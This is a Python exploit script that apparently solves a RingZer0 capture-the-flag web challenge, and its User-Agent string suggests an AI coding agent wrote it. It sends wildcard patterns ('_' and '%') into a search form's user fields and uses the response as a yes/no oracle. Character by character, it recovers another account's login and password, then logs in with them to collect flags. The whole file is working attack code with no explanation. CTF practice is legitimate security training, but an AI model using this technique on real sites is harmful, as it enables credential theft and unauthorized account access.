#!/usr/bin/env python3
import html
import re
import string
import sys
import time
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10358/"
ORG = "The Rabbit Hole Farm"
ALPHABET = string.ascii_lowercase + string.digits + "-"


def clean(s):
    s = re.sub(r"<script.*?</script>", " ", s, flags=re.I | re.S)
    s = re.sub(r"<style.*?</style>", " ", s, flags=re.I | re.S)
    s = re.sub(r"<[^>]+>", " ", s)
    return re.sub(r"\s+", " ", html.unescape(s)).strip()


def post(data, retries=3):
    body = urllib.parse.urlencode(data).encode()
    last = None
    for _ in range(retries):
        try:
            req = urllib.request.Request(
                BASE,
                data=body,
                headers={"User-Agent": "codex-farmer3-prefix/1.0", "Content-Type": "application/x-www-form-urlencoded"},
            )
            with urllib.request.urlopen(req, timeout=12) as r:
                return r.read().decode("utf-8", errors="replace")
        except Exception as e:
            last = e
            time.sleep(0.5)
    raise last


def names(text):
    return [clean(x) for x in re.findall(r"<h2>(.*?)</h2>", text, re.S)]


def oracle(field, pattern):
    text = post({"search": "search", "user##organization": ORG, field: pattern})
    return ORG in names(text)


def max_len(field, limit=80):
    best = 0
    for n in range(1, limit + 1):
        if oracle(field, "_" * n):
            best = n
        else:
            return best
    return best


def recover(field):
    length = max_len(field)
    print(f"{field} length={length}", flush=True)
    prefix = ""
    while len(prefix) < length:
        hits = []
        for ch in ALPHABET:
            if oracle(field, prefix + ch + "%"):
                hits.append(ch)
        print(f"{field} prefix={prefix!r} hits={hits}", flush=True)
        if len(hits) != 1:
            return prefix, hits
        prefix += hits[0]
    return prefix, []


def try_login(login_value, password_value):
    text = post({"login": "login", "user##login": login_value, "user##password": password_value})
    c = clean(text)
    flags = re.findall(r"FLAG-[A-Za-z0-9_.:-]+|[A-Z0-9_]+\\{[^}]+\\}", c)
    return "Invalid credentials" not in c, flags, c[:1200]


def main():
    login, login_amb = recover("user##login")
    password, password_amb = recover("user##password")
    print(f"RECOVERED login={login!r} login_amb={login_amb} password={password!r} password_amb={password_amb}")
    ok, flags, snippet = try_login(login, password)
    print(f"LOGIN_RESULT ok={ok} flags={flags}")
    print(snippet)


if __name__ == "__main__":
    sys.exit(main())
